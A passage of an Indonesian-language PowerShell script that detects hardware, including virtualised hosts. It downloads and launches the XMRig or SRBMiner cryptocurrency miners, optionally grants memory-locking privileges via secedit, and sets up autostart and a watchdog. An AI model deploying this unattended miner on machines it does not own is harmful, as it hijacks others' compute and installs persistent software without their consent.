        if ($State.HasVgpuNvidia -eq '1') { Add-WarnNote 'Mode NVIDIA vGPU terdeteksi; pastikan komputasi CUDA diizinkan hypervisor.' }
    } elseif ($State.NvidiaSmiGpus -eq 1) {
        $State.TopologyId = 'T2'
        $State.TopologyDesc = 'Single-GPU NVIDIA (1 unit siap)'
        if ($State.HasVgpuNvidia -eq '1') { Add-WarnNote 'Mode NVIDIA vGPU terdeteksi; pastikan komputasi CUDA diizinkan hypervisor.' }
    } elseif ($State.HasAmdDgpu -eq '1' -and $hasOcl) {
        $State.TopologyId = 'T3'
        $State.TopologyDesc = 'GPU AMD + OpenCL Ready'
    } elseif ($State.HasNvidiaPci -eq '1') {
        $State.TopologyId = 'T4'
        $State.TopologyDesc = 'GPU NVIDIA terdeteksi, Driver/CUDA belum siap'
        $State.GpuCompatible = '0'
        Add-Blocker 'Adapter NVIDIA terdeteksi tetapi nvidia-smi tidak melaporkan GPU aktif.'
    } elseif ($State.HasAmdDgpu -eq '1') {
        $State.TopologyId = 'T4'
        $State.TopologyDesc = 'GPU AMD terdeteksi, OpenCL/Driver belum siap'
        $State.GpuCompatible = '0'
        Add-Blocker 'Adapter AMD dGPU terdeteksi tetapi OpenCL.dll / amdocl64.dll tidak ditemukan.'
    } elseif ($State.HasAmdIgpu -eq '1') {
        $State.TopologyId = 'T4'
        $State.TopologyDesc = 'AMD iGPU/APU Terdeteksi'
        if ($Cfg.AllowIgpu -eq '1' -and $hasOcl) {
            Add-WarnNote 'Mode --allow-igpu aktif pada AMD iGPU/APU; performa pearlhash terbatas.'
        } else {
            $State.GpuCompatible = '0'
            Add-Blocker 'Hanya AMD iGPU/APU terdeteksi; gunakan --allow-igpu jika ingin mencoba.'
        }
    } elseif ($State.HasIntelPci -eq '1') {
        $State.TopologyId = 'T4'
        $State.TopologyDesc = if ($State.HasIntelDgpu -eq '1') { 'Intel dGPU (Arc/Data Center) Terdeteksi' } else { 'Intel iGPU Terdeteksi' }
        if ($Cfg.AllowIgpu -eq '1' -and $hasOcl) {
            Add-WarnNote 'Mode --allow-igpu/--allow-intel aktif; pastikan driver OpenCL Intel mendukung pearlhash.'
        } else {
            $State.GpuCompatible = '0'
            Add-Blocker 'GPU Intel terdeteksi; tidak aktif secara default (pakai --allow-intel jika ingin menguji).'
        }
    } else {
        $State.TopologyId = 'T5'
        $State.TopologyDesc = if ($State.HasBmcDisplay -eq '1' -and $State.HasVirtualGpu -eq '0') {
            "CPU-only / BMC Display Saja ($($State.EnvType))"
        } else {
            "CPU-only / Display Virtual ($($State.EnvType))"
        }
        $State.GpuCompatible = '0'
        Add-Blocker 'Tidak ada GPU fisik NVIDIA/AMD siap pakai untuk algoritma GPU pearlhash.'
    }

    if ($State.HasNvidiaPci -eq '1' -and $State.NvidiaSmiGpus -gt 0 -and -not $hasCuda) {
        Add-WarnNote 'nvcuda.dll tidak ditemukan di System32; CUDA mungkin gagal diinisialisasi.'
    }

    if ($Cfg.Engine -eq 'cpu') {
        $State.ActiveEngine = 'cpu'
        $State.IncompatReasons.Clear()
        $State.TopologyId = 'T6'
        $State.TopologyDesc = 'Mode CPU Dipaksa (--engine cpu / Monero XMR)'
        $State.Compatible = $State.CpuCompatible
        if ($State.CpuCompatible -ne '1') {
            Add-Blocker "Arsitektur $($State.Arch) tidak didukung untuk XMRig Windows x64."
        }
    } elseif ($Cfg.Engine -eq 'gpu') {
        $State.ActiveEngine = 'gpu'
        $State.Compatible = $State.GpuCompatible
    } else {
        if ($State.GpuCompatible -eq '1') {
            $State.ActiveEngine = 'gpu'
            $State.Compatible = '1'
        } elseif ($Cfg.AutoCpuFallback -eq '1' -and $State.CpuCompatible -eq '1') {
            $State.ActiveEngine = 'cpu'
            $State.Compatible = '1'
            $State.FallbackReason = ($State.IncompatReasons -join '; ')
            $State.IncompatReasons.Clear()
            $State.TopologyId = 'T6'
            $State.TopologyDesc = 'Auto-Fallback CPU Mode (Monero XMR / RandomX)'
            Add-WarnNote "GPU tidak kompatibel ($($State.FallbackReason)); otomatis beralih ke mode CPU (XMR)."
        } else {
            $State.ActiveEngine = 'gpu'
            $State.Compatible = '0'
        }
    }

    if ($State.ActiveEngine -eq 'cpu') {
        if ($State.MemAvailMb -gt 0 -and $State.MemAvailMb -lt 2300) {
            Add-WarnNote "RAM bebas < 2.3 GiB ($($State.MemAvailMb) MiB); RandomX otomatis beralih ke light mode."
        }
        if ($State.CpuL3Mb -eq 0 -and $State.EnvIsVirt -eq '1') {
            Add-WarnNote 'L3CacheSize dilaporkan 0 oleh hypervisor (normal pada QEMU/KVM); jumlah thread optimal sebaiknya diuji benchmark.'
        }
        if ($State.Unprivileged -eq '1') {
            Add-WarnNote "User non-admin ('$($State.UserName)'); MSR mod & pengaturan SeLockMemoryPrivilege dilewati."
        } elseif ($State.HugepagesPriv -eq 'missing') {
            Add-WarnNote 'SeLockMemoryPrivilege belum aktif pada sesi ini (penting untuk HugePages Windows).'
        }
    }

    Auto-ChooseInstallDir
    $instMb = Get-DirAvailMb $State.InstallDir
    $minDisk = if ($State.ActiveEngine -eq 'cpu') { 50 } else { 150 }
    if ($instMb -lt $minDisk) {
        $State.Compatible = '0'
        Add-Blocker "Ruang disk di $($State.InstallDir) kurang ($instMb MiB, minimal $minDisk MiB)."
    } elseif ($instMb -lt 512) {
        Add-WarnNote "Ruang disk di $($State.InstallDir) mulai sempit ($instMb MiB bebas)."
    }

    if ($State.MemAvailMb -gt 0 -and $State.MemAvailMb -lt 512) {
        Add-WarnNote "RAM bebas rendah ($($State.MemAvailMb) MiB); rawan gagal alokasi."
    }

    if ([int]$Cfg.XmrThreads -gt 0) {
        $State.XmrThreadsLabel = [string]$Cfg.XmrThreads
    } else {
        $State.XmrThreadsLabel = "auto (hint=$($Cfg.XmrMaxHint)%)"
    }

    if ($Cfg.Action -eq 'plan' -or $Cfg.Action -eq 'check' -or $State.Compatible -eq '1') {
        Auto-DecidePool
    } else {
        $State.SelectedPool = if ($State.ActiveEngine -eq 'cpu') { $Cfg.XmrPool } else { $Cfg.Pool }
        $State.PoolStatus = 'dilewati (host tidak kompatibel)'
    }

    if ($Cfg.Foreground -eq '1') {
        $Cfg.Watchdog = '0'
    } elseif ($Cfg.Watchdog -eq 'auto') {
        $Cfg.Watchdog = '1'
    }

    Auto-DecideAutostart
    if ($Cfg.Autostart -eq '1') {
        if ($State.InstallVolatile -eq '1') {
            Add-WarnNote "Install dir '$($State.InstallDir)' di TEMP; disarankan pakai --install-dir persisten (mis. C:\ProgramData\srbminer)."
        }
        if ($State.AutostartNote) { Add-WarnNote "Autostart: $($State.AutostartNote)" }
    } elseif ($State.AutostartNote) {
        Add-WarnNote "Autostart tidak aktif: $($State.AutostartNote)"
    }
}

function Show-Plan {
    $verdict = if ($State.Compatible -ne '1') {
        'TIDAK KOMPATIBEL (STOP)'
    } elseif ($State.ActiveEngine -eq 'cpu' -and $State.FallbackReason) {
        'KOMPATIBEL VIA FALLBACK CPU (XMR)'
    } elseif ($State.ActiveEngine -eq 'cpu') {
        'KOMPATIBEL - CPU MODE (XMR)'
    } else {
        'KOMPATIBEL - GPU MODE (PRL)'
    }

    if ($State.ActiveEngine -eq 'cpu') {
        $wDisplay = "$($Cfg.XmrWallet) ($($State.XmrWalletSource))"
        $minerLabel = "XMRig v$($Cfg.XmrigVer) (rx/0 - Monero XMR)"
        $modeLabel = "threads=$($State.XmrThreadsLabel) | tls=$($State.XmrTlsResolved)"
    } else {
        $wDisplay = if ($Cfg.NockAddr) { "$($Cfg.Wallet)+$($Cfg.NockAddr) ($($State.WalletSource))" } else { "$($Cfg.Wallet) ($($State.WalletSource))" }
        $minerLabel = "SRBMiner-Multi v$($Cfg.MinerVer) (pearlhash - Pearl PRL)"
        $modeLabel = $Cfg.Mode
    }

    $rule = '--------------------------------------------------------------------------'
    $e = [Console]::Error
    $e.WriteLine('')
    $e.WriteLine($rule)
    $e.WriteLine("  Autonomous Windows Hybrid Miner Engine Plan (v$ScriptVersion)")
    $e.WriteLine($rule)
    $e.WriteLine("  Topology     : [$($State.TopologyId)] $($State.TopologyDesc)")
    $e.WriteLine("  Engine Aktif : $($State.ActiveEngine) (diminta=$($Cfg.Engine), cpu-fallback=$($Cfg.AutoCpuFallback))")
    $e.WriteLine("  Verdict      : $verdict")

    if ($State.IncompatReasons.Count -gt 0) {
        $e.WriteLine('  Blocker      :')
        foreach ($r in $State.IncompatReasons) { $e.WriteLine("    - $r") }
    }
    if ($State.WarnNotes.Count -gt 0) {
        $e.WriteLine('  Peringatan   :')
        foreach ($w in $State.WarnNotes) { $e.WriteLine("    ! $w") }
    }

    $e.WriteLine('')
    $e.WriteLine('[SISTEM & RUNTIME]')
    $e.WriteLine("  User / Priv  : $($State.UserName) | $($State.PrivLabel)")
    $e.WriteLine("  OS / Build   : $($State.OsName) ($($State.OsVersion) build $($State.OsBuild)) | $($State.Arch)")
    $e.WriteLine("  Env / Shell  : $($State.EnvType) | PS=$($State.PsVersion) | .NET=$($State.DotNetVersion)")
    $e.WriteLine("  Uptime       : up $($State.UptimeStr)")
    $e.WriteLine("  Runtime Libs : $($State.RuntimeLibs)")

    $e.WriteLine('')
    $e.WriteLine('[CPU, RAM & PAGEFILE]')
    $e.WriteLine("  CPU          : $($State.CpuModel) ($($State.CpuCores)C/$($State.CpuLogical)T | L3=$($State.CpuL3Mb) MB)")
    $e.WriteLine("  CPU Flags    : $($State.CpuFlags) | LockMem=$($State.HugepagesPriv)")
    $e.WriteLine("  RAM          : $(Format-Kb $State.MemTotalKb) total | $(Format-Kb $State.MemUsedKb) terpakai ($($State.MemPct)%) | $(Format-Kb $State.MemAvailKb) bebas")
    $swUsed = [Math]::Max(0, ($State.SwapTotalKb - $State.SwapFreeKb))
    $e.WriteLine("  Pagefile     : $(Format-Kb $State.SwapTotalKb) total | $(Format-Kb $swUsed) terpakai | $(Format-Kb $State.SwapFreeKb) bebas")

    $e.WriteLine('')
    $e.WriteLine('[DISK & DRIVE]')
    if ($State.DiskReport.Count -gt 0) {
        foreach ($d in $State.DiskReport) { $e.WriteLine("  $d") }
    } else {
        $e.WriteLine('  (drive tidak terbaca)')
    }

    $e.WriteLine('')
    $e.WriteLine('[GPU & AKSELERATOR]')
    $e.WriteLine("  Ringkasan    : $($State.GpuSummary)")
    if ($State.PciGpuLines.Count -gt 0) {
        $e.WriteLine('  Display Dev  :')
        foreach ($p in $State.PciGpuLines) { $e.WriteLine("    - $p") }
    }
    if ($State.NvidiaDetail.Count -gt 0) {
        $e.WriteLine('  nvidia-smi   :')
        foreach ($n in $State.NvidiaDetail) { $e.WriteLine("    - $n") }
    }
    if ($State.NvidiaMigInfo) { $e.WriteLine("  NVIDIA MIG   : $($State.NvidiaMigInfo)") }
    if ($State.NvidiaVirtMode) { $e.WriteLine("  NVIDIA Virt  : $($State.NvidiaVirtMode)") }

    $e.WriteLine('')
    $e.WriteLine('[JARINGAN, TOOLS & RENCANA MINING]')
    $e.WriteLine("  IP / DNS     : $($State.LocalIp) | DNS: $($State.DnsServers)")
    $e.WriteLine("  Tools Ada    : $($State.ToolsAvail)")
    $e.WriteLine("  Tools Kurang : $($State.ToolsMiss)")
    $asLbl = if ($Cfg.Autostart -eq '1') { "ON ($($State.AutostartMethod))" } elseif ($State.AutostartNote) { "off ($($State.AutostartNote))" } else { 'off' }
    $e.WriteLine("  Install Dir  : $($State.InstallDir) ($($State.InstallSource))")
    $e.WriteLine("  State Dir    : $($State.DataDir) (run=$($State.RuntimeDir))")
    $e.WriteLine("  Miner        : $minerLabel")
    $e.WriteLine("  Pool         : $($State.SelectedPool) ($($State.PoolStatus))")
    $e.WriteLine("  Mode/Worker  : $modeLabel | worker=$($Cfg.Worker) | watchdog=$($Cfg.Watchdog)")
    $e.WriteLine("  Autostart    : $asLbl")
    $e.WriteLine("  Wallet       : $wDisplay")
    $e.WriteLine($rule)
}

function Validate-WalletAndMode {
    if ($State.ActiveEngine -eq 'cpu') {
        if ([string]::IsNullOrEmpty($Cfg.XmrWallet)) { Fail-Exit 'Alamat wallet XMR kosong.' }
        if ($Cfg.XmrWallet -notmatch '^[48]') { Fail-Exit "Format alamat wallet Monero (XMR) harus berawalan 4... atau 8...: $($Cfg.XmrWallet)" }
        if ($Cfg.XmrWallet -notmatch '^[A-Za-z0-9]+$') { Fail-Exit "Alamat wallet XMR mengandung karakter tidak valid: $($Cfg.XmrWallet)" }
        $State.FullWallet = $Cfg.XmrWallet
        return
    }

    if ($Cfg.Wallet.StartsWith('pps:'))  { $Cfg.Mode = 'pps';  $Cfg.Wallet = $Cfg.Wallet.Substring(4) }
    if ($Cfg.Wallet.StartsWith('solo:')) { $Cfg.Mode = 'solo'; $Cfg.Wallet = $Cfg.Wallet.Substring(5) }
    if (@('prop', 'pps', 'solo') -notcontains $Cfg.Mode) {
        Fail-Exit "Mode tidak valid: '$($Cfg.Mode)' (pilih: prop, pps, atau solo)."
    }
    if ([string]::IsNullOrEmpty($Cfg.Wallet)) { Fail-Exit 'Alamat wallet kosong.' }
    if ($Cfg.Wallet -match '^(tprl1|rprl1)') { Fail-Exit "Alamat '$($Cfg.Wallet)' adalah TESTNET. Gunakan alamat mainnet prl1..." }
    if ($Cfg.Wallet -match '^0[xX]') { Fail-Exit 'Alamat 0x... tidak didukung untuk Pearl mainnet. Gunakan prl1...' }
    if (-not $Cfg.Wallet.StartsWith('prl1')) { Fail-Exit "Format alamat wallet harus berawalan prl1...: $($Cfg.Wallet)" }
    if ($Cfg.Wallet -notmatch '^[A-Za-z0-9]+$') { Fail-Exit "Alamat wallet mengandung karakter tidak valid: $($Cfg.Wallet)" }

    if ($Cfg.NockAddr) {
        if ($Cfg.NockAddr -match '^0[xX]') { Fail-Exit 'Nockchain merge mining wajib alamat native Nockchain, bukan 0x...' }
        if ($Cfg.NockAddr -notmatch '^[A-Za-z0-9_-]+$') { Fail-Exit 'Alamat Nockchain mengandung karakter tidak valid.' }
    }

    $fw = if ($Cfg.NockAddr) { "$($Cfg.Wallet)+$($Cfg.NockAddr)" } else { $Cfg.Wallet }
    if ($Cfg.Mode -in @('pps', 'solo')) { $fw = "$($Cfg.Mode):$fw" }
    $State.FullWallet = $fw
}

# [4] Provisioning Engine
function Test-ZipArchive {
    param([string]$ZipPath, [string]$ExpectedSha = '')
    if (-not (Test-Path -LiteralPath $ZipPath)) { return $false }
    if ((Get-Item -LiteralPath $ZipPath).Length -lt 22) { return $false }

    $fs = $null
    try {
        $fs = [System.IO.File]::OpenRead($ZipPath)
        $hdr = New-Object byte[] 4
        [void]$fs.Read($hdr, 0, 4)
        $isZip = ($hdr[0] -eq 0x50 -and $hdr[1] -eq 0x4B -and ($hdr[2] -eq 0x03 -or $hdr[2] -eq 0x05 -or $hdr[2] -eq 0x07))
        if (-not $isZip) {
            Log-Err "File terunduh bukan arsip ZIP yang valid: $ZipPath"
            return $false
        }
    } catch {
        return $false
    } finally {
        if ($fs) { $fs.Dispose() }
    }

    if ($ExpectedSha) {
        $actual = (Get-FileHash -LiteralPath $ZipPath -Algorithm SHA256).Hash.ToLowerInvariant()
        if ($actual -ne $ExpectedSha.Trim().ToLowerInvariant()) {
            Fail-Exit "Checksum SHA-256 tidak cocok! Diharapkan: $ExpectedSha | Aktual: $actual"
        }
        Log-Ok 'Checksum SHA-256 cocok.'
    }

    Add-Type -AssemblyName System.IO.Compression.FileSystem
    $za = $null
    try {
        $za = [System.IO.Compression.ZipFile]::OpenRead($ZipPath)
        return ($za.Entries.Count -gt 0)
    } catch {
        Log-Err "Arsip ZIP rusak atau tidak lengkap: $($_.Exception.Message)"
        return $false
    } finally {
        if ($za) { $za.Dispose() }
    }
}

function Expand-ZipSafe {
    param([string]$ZipPath, [string]$DestDir)
    Add-Type -AssemblyName System.IO.Compression.FileSystem
    $za = [System.IO.Compression.ZipFile]::OpenRead($ZipPath)
    try {
        $destFull = [System.IO.Path]::GetFullPath($DestDir).TrimEnd('\') + '\'
        foreach ($entry in $za.Entries) {
            $targetPath = [System.IO.Path]::GetFullPath((Join-Path $DestDir $entry.FullName))
            if (-not $targetPath.StartsWith($destFull, [System.StringComparison]::OrdinalIgnoreCase)) {
                throw "Zip slip detected: $($entry.FullName)"
            }
            if ([string]::IsNullOrEmpty($entry.Name)) {
                [void](Ensure-Dir $targetPath)
            } else {
                [void](Ensure-Dir (Split-Path -Path $targetPath -Parent))
                [System.IO.Compression.ZipFileExtensions]::ExtractToFile($entry, $targetPath, $true)
            }
        }
    } finally {
        $za.Dispose()
    }
}

function Provision-MinerBinary {
    if (-not (Ensure-Dir $State.RuntimeDir) -or -not (Ensure-Dir $State.DataDir) -or -not (Ensure-Dir $State.InstallDir)) {
        Fail-Exit "Gagal membuat direktori instalasi/state: $($State.InstallDir)"
    }
    if (-not (Test-DirExecWrite $State.InstallDir)) {
        Fail-Exit "Direktori '$($State.InstallDir)' tidak bisa ditulis atau dieksekusi."
    }

    $mb = Get-DirAvailMb $State.InstallDir
    if ($State.ActiveEngine -eq 'cpu') {
        if ($mb -lt 50) { Fail-Exit "Ruang disk di '$($State.InstallDir)' kurang ($mb MiB, butuh >=50 MiB)." }
        if (Test-Path -LiteralPath $State.XmrigBin) {
            Log-Ok "Binary XMRig sudah tersedia: $($State.XmrigBin)"
            return
        }
        $existing = Get-ChildItem -Path $State.InstallDir -Filter 'xmrig.exe' -Recurse -ErrorAction SilentlyContinue | Select-Object -First 1
        if ($existing) {
            $State.XmrigBin = $existing.FullName
            $State.XmrigDir = $existing.DirectoryName
            Log-Ok "Binary XMRig ditemukan: $($State.XmrigBin)"
            return
        }
        if ((Test-Path -LiteralPath $State.XmrigArchive) -and (Test-ZipArchive $State.XmrigArchive $Cfg.XmrigSha256)) {
            Log-Info "Menggunakan arsip lokal XMRig: $($State.XmrigArchive)"
        } else {
            Remove-Item -LiteralPath $State.XmrigArchive -Force -ErrorAction SilentlyContinue
            Log-Info "Mengunduh XMRig v$($Cfg.XmrigVer): $($State.XmrigUrlResolved)"
            if (-not (Invoke-NetDownload $State.XmrigUrlResolved $State.XmrigArchive)) {
                Fail-Exit "Gagal mengunduh XMRig dari $($State.XmrigUrlResolved)"
            }
            if (-not (Test-ZipArchive $State.XmrigArchive $Cfg.XmrigSha256)) {
                Remove-Item -LiteralPath $State.XmrigArchive -Force -ErrorAction SilentlyContinue
                Fail-Exit 'Unduhan XMRig gagal verifikasi ZIP.'
            }
        }
        Log-Info "Mengekstrak XMRig ke $($State.InstallDir) ..."
        Expand-ZipSafe $State.XmrigArchive $State.InstallDir
        if (-not (Test-Path -LiteralPath $State.XmrigBin)) {
            $found = Get-ChildItem -Path $State.InstallDir -Filter 'xmrig.exe' -Recurse -ErrorAction SilentlyContinue | Select-Object -First 1
            if (-not $found) {
                Fail-Exit "xmrig.exe tidak ditemukan setelah ekstraksi (cek apakah diblokir antivirus)."
            }
            $State.XmrigBin = $found.FullName
            $State.XmrigDir = $found.DirectoryName
        }
        Log-Ok "XMRig siap: $($State.XmrigBin)"
        return
    }

    if ($mb -lt 150) { Fail-Exit "Ruang disk di '$($State.InstallDir)' kurang ($mb MiB, butuh >=150 MiB)." }
    if (Test-Path -LiteralPath $State.MinerBin) {
        Log-Ok "Binary SRBMiner-MULTI sudah tersedia: $($State.MinerBin)"
        return
    }
    $existingGpu = Get-ChildItem -Path $State.InstallDir -Filter 'SRBMiner-MULTI.exe' -Recurse -ErrorAction SilentlyContinue | Select-Object -First 1
    if ($existingGpu) {
        $State.MinerBin = $existingGpu.FullName
        $State.MinerDir = $existingGpu.DirectoryName
        Log-Ok "Binary SRBMiner-MULTI ditemukan: $($State.MinerBin)"
        return
    }
    if ((Test-Path -LiteralPath $State.MinerArchive) -and (Test-ZipArchive $State.MinerArchive $Cfg.MinerSha256)) {
        Log-Info "Menggunakan arsip lokal SRBMiner-Multi: $($State.MinerArchive)"
    } else {
        Remove-Item -LiteralPath $State.MinerArchive -Force -ErrorAction SilentlyContinue
        Log-Info "Mengunduh SRBMiner-Multi v$($Cfg.MinerVer): $($State.MinerUrlResolved)"
        if (-not (Invoke-NetDownload $State.MinerUrlResolved $State.MinerArchive)) {
            Fail-Exit "Gagal mengunduh SRBMiner-Multi dari $($State.MinerUrlResolved)"
        }
        if (-not (Test-ZipArchive $State.MinerArchive $Cfg.MinerSha256)) {
            Remove-Item -LiteralPath $State.MinerArchive -Force -ErrorAction SilentlyContinue
            Fail-Exit 'Unduhan SRBMiner-Multi gagal verifikasi ZIP.'
        }
    }
    Log-Info "Mengekstrak SRBMiner-Multi ke $($State.InstallDir) ..."
    Expand-ZipSafe $State.MinerArchive $State.InstallDir
    if (-not (Test-Path -LiteralPath $State.MinerBin)) {
        $found = Get-ChildItem -Path $State.InstallDir -Filter 'SRBMiner-MULTI.exe' -Recurse -ErrorAction SilentlyContinue | Select-Object -First 1
        if (-not $found) {
            Fail-Exit "SRBMiner-MULTI.exe tidak ditemukan setelah ekstraksi (cek apakah diblokir antivirus)."
        }
        $State.MinerBin = $found.FullName
        $State.MinerDir = $found.DirectoryName
    }
    Log-Ok "SRBMiner-MULTI siap: $($State.MinerBin)"
}

function Optimize-CpuHugepages {
    $ErrorActionPreference = 'Continue'
    if ($State.ActiveEngine -ne 'cpu') { return }
    if ($Cfg.XmrHugepages -eq '0') { return }
    if ($State.Unprivileged -ne '0') { return }
    if ($State.MemAvailMb -gt 0 -and $State.MemAvailMb -lt 2600) { return }
    if ($State.HugepagesPriv -eq 'granted') {
        Log-Ok 'SeLockMemoryPrivilege sudah aktif (HugePages Windows siap).'
        return
    }
    if ($Cfg.XmrHugepages -ne '1') {
        Log-Info 'Tip: jalankan dengan --xmr-hugepages untuk menambahkan SeLockMemoryPrivilege bagi Administrators.'
        return
    }
    # Explicit opt-in: safely append Administrators SID (*S-1-5-32-544) and current SID to SeLockMemoryPrivilege
    if (-not (Get-Command 'secedit.exe' -ErrorAction SilentlyContinue)) { return }
    $tmpCfg = Join-Path $State.RuntimeDir ("sec_" + $PID + ".inf")
    $tmpNew = Join-Path $State.RuntimeDir ("sec_new_" + $PID + ".inf")
    $tmpDb  = Join-Path $State.RuntimeDir ("sec_" + $PID + ".sdb")
    [void]$State.CleanupFiles.Add($tmpCfg)
    [void]$State.CleanupFiles.Add($tmpNew)
    [void]$State.CleanupFiles.Add($tmpDb)
    try {
        & secedit.exe /export /areas USER_RIGHTS /cfg $tmpCfg /quiet 2>$null
        if (-not (Test-Path -LiteralPath $tmpCfg)) { return }
        $lines = Get-Content -LiteralPath $tmpCfg -Encoding Unicode
        $found = $false
        $out = New-Object System.Collections.Generic.List[string]
        $sidAdmin = '*S-1-5-32-544'
        $sidCur = '*' + $State.UserSid
        foreach ($ln in $lines) {
            if ($ln -match '^\s*SeLockMemoryPrivilege\s*=\s*(.*)$') {
                $found = $true
                $cur = $matches[1].Trim()
                $parts = @($cur -split ',' | Where-Object { $_ -ne '' })
                if ($parts -notcontains $sidAdmin) { $parts += $sidAdmin }
                if ($State.UserSid -and ($parts -notcontains $sidCur)) { $parts += $sidCur }
                [void]$out.Add('SeLockMemoryPrivilege = ' + ($parts -join ','))
            } else {
                [void]$out.Add($ln)
            }
        }
        if (-not $found) {
            $inserted = $false
            $out2 = New-Object System.Collections.Generic.List[string]
            foreach ($ln in $out) {
                [void]$out2.Add($ln)
                if (-not $inserted -and $ln -match '^\[Privilege Rights\]') {
                    $vals = if ($State.UserSid -and $sidCur -ne $sidAdmin) { "$sidAdmin,$sidCur" } else { $sidAdmin }
                    [void]$out2.Add("SeLockMemoryPrivilege = $vals")
                    $inserted = $true
                }
            }
            $out = $out2
        }
        [System.IO.File]::WriteAllLines($tmpNew, $out.ToArray(), [System.Text.Encoding]::Unicode)
        & secedit.exe /configure /db $tmpDb /cfg $tmpNew /areas USER_RIGHTS /quiet 2>$null
        if ($LASTEXITCODE -eq 0) {
            $State.HugepagesPriv = 'configured (reboot/relogon)'
            Log-Ok 'SeLockMemoryPrivilege dikonfigurasi (berlaku penuh setelah logon ulang / reboot).'
        } else {
            Log-Warn 'secedit /configure mengembalikan non-zero; dilewati.'
        }
    } catch {
        Log-Warn "Gagal mengatur SeLockMemoryPrivilege: $($_.Exception.Message)"
    }
}

function Run-CapturedProcess {
    param([string]$FilePath, [string]$Arguments, [string]$WorkingDir, [int]$TimeoutSec = 30)
    $psi = New-Object System.Diagnostics.ProcessStartInfo
    $psi.FileName = $FilePath
    $psi.Arguments = $Arguments
    $psi.WorkingDirectory = $WorkingDir
    $psi.UseShellExecute = $false
    $psi.CreateNoWindow = $true
    $psi.RedirectStandardOutput = $true
    $psi.RedirectStandardError = $true
    $p = New-Object System.Diagnostics.Process
    $p.StartInfo = $psi
    [void]$p.Start()
    $outTask = $p.StandardOutput.ReadToEndAsync()
    $errTask = $p.StandardError.ReadToEndAsync()
    if (-not $p.WaitForExit($TimeoutSec * 1000)) {
        try { $p.Kill() } catch {}
        return @{ ExitCode = -1; Output = 'TIMEOUT' }
    }
    $p.WaitForExit()
    $txt = ($outTask.Result + "`n" + $errTask.Result).Trim()
    return @{ ExitCode = [int]$p.ExitCode; Output = $txt }
}

function Probe-MinerDevices {
    [void](Ensure-Dir $State.RuntimeDir)
    if ($State.ActiveEngine -eq 'cpu') {
        Log-Info 'Memvalidasi binary XMRig (--version)...'
        $res = Run-CapturedProcess $State.XmrigBin '--version' $State.XmrigDir 20
        if ($res.ExitCode -ne 0) {
            [Console]::Error.WriteLine($res.Output)
            Fail-Exit "XMRig gagal dieksekusi (exit=$($res.ExitCode))."
        }
        Log-Ok 'Probe XMRig lolos:'
        ($res.Output -split '\r?\n' | Select-Object -First 6) | ForEach-Object { [Console]::Error.WriteLine("  | $_") }
        return
    }

    Log-Info 'Memvalidasi binary & GPU dengan --list-devices...'
    $res = Run-CapturedProcess $State.MinerBin '--list-devices' $State.MinerDir 30
    $hits = @($res.Output -split '\r?\n' | Where-Object { $_ -imatch 'GPU\s*\d|GeForce|RTX|GTX|Tesla|Quadro|Radeon|AMD|NVIDIA|Arc|Device\s*#' }).Count
    $State.DeviceProbeCount = $hits

    if ($res.ExitCode -ne 0 -or $hits -eq 0 -or $res.Output -imatch 'no gpu|0 gpu|no devices|no opencl platforms|cuda driver version is insufficient') {
        [Console]::Error.WriteLine($res.Output)
        if ($Cfg.Engine -eq 'auto' -and $Cfg.AutoCpuFallback -eq '1' -and $State.CpuCompatible -eq '1') {
            Log-Warn 'Tidak ada GPU yang didukung SRBMiner-MULTI; otomatis fallback ke mode CPU (XMR)...'
            $State.ActiveEngine = 'cpu'
            $State.FallbackReason = 'SRBMiner-MULTI --list-devices tidak menemukan GPU kompatibel'
            $State.TopologyId = 'T6'
            $State.TopologyDesc = 'Auto-Fallback CPU Mode (Monero XMR / RandomX)'
            Validate-WalletAndMode
            Auto-DecidePool
            Provision-MinerBinary
            Optimize-CpuHugepages
            Probe-MinerDevices
            return
        }
        Fail-Exit 'Tidak ada GPU yang didukung terdeteksi oleh SRBMiner-MULTI.'
    }
    Log-Ok "Probe GPU lolos ($hits baris cocok):"
    ($res.Output -split '\r?\n' | Select-Object -First 20) | ForEach-Object { [Console]::Error.WriteLine("  | $_") }
}

# [5] Process Hygiene, Runner, Watchdog & Boot Autostart
function Test-PidAlive {
    param([int]$TargetPid)
    if ($TargetPid -le 0) { return $false }
    try {
        $p = Get-Process -Id $TargetPid -ErrorAction Stop
        return (-not $p.HasExited)
    } catch {
        return $false
    }
}

function Get-ProcInfo {
    param([int]$TargetPid)
    $rows = Get-CimOrWmi 'Win32_Process' "ProcessId=$TargetPid"
    if ($rows.Count -gt 0) { return $rows[0] }
    return $null
}

function Test-PidMatchesWorker {
    param([int]$TargetPid, [string]$Role, [string]$Worker)
    if (-not (Test-PidAlive $TargetPid)) { return $false }
    $info = Get-ProcInfo $TargetPid
    if (-not $info) { return $true }
    $cmd = [string]$info.CommandLine
    if ([string]::IsNullOrEmpty($cmd)) {
        if ($Role -eq 'miner' -and ([string]$info.Name -imatch '^(xmrig|SRBMiner-MULTI)\.exe$')) { return $true }
        return $false
    }
    if ($Role -eq 'miner') {
        return ($cmd -imatch ("SRBMiner-MULTI.*--worker\s+[\x22']?" + [regex]::Escape($Worker) + "[\x22']?(\s|$)") -or
                $cmd -imatch ("xmrig.*-p\s+[\x22']?" + [regex]::Escape($Worker) + "[\x22']?(\s|$)") -or
                $cmd -imatch ("run_" + [regex]::Escape($Worker) + "(_bg)?\.cmd"))
    }
    if ($Role -eq 'watchdog') {
        return ($cmd -imatch ("srbminer_wd_" + [regex]::Escape($Worker) + "\.ps1") -or
                $cmd -imatch ("boot_" + [regex]::Escape($Worker) + "\.ps1"))
    }
    return $false
}

function Read-AlivePid {
    param([string]$PidFile, [string]$Role, [string]$Worker)
    if (-not $PidFile -or -not (Test-Path -LiteralPath $PidFile)) { return 0 }
    try {
        $raw = ([System.IO.File]::ReadAllText($PidFile)).Trim()
        if (-not (Test-UInt $raw)) { return 0 }
        $p = [int]$raw
        if (Test-PidMatchesWorker $p $Role $Worker) { return $p }
    } catch {}
    return 0
}

function Get-MatchingMinerPids {
    param([string]$Worker)
    $res = New-Object System.Collections.Generic.List[int]
    $esc = [regex]::Escape($Worker)
    foreach ($proc in (Get-CimOrWmi 'Win32_Process')) {
        $pidNum = [int]$proc.ProcessId
        if ($pidNum -eq $PID) { continue }
        $cmd = [string]$proc.CommandLine
        if (-not $cmd) { continue }
        if ($cmd -imatch ("SRBMiner-MULTI.*--worker\s+[\x22']?$esc[\x22']?(\s|$)") -or
            $cmd -imatch ("xmrig.*-p\s+[\x22']?$esc[\x22']?(\s|$)") -or
            $cmd -imatch ("run_${esc}(_bg)?\.cmd")) {
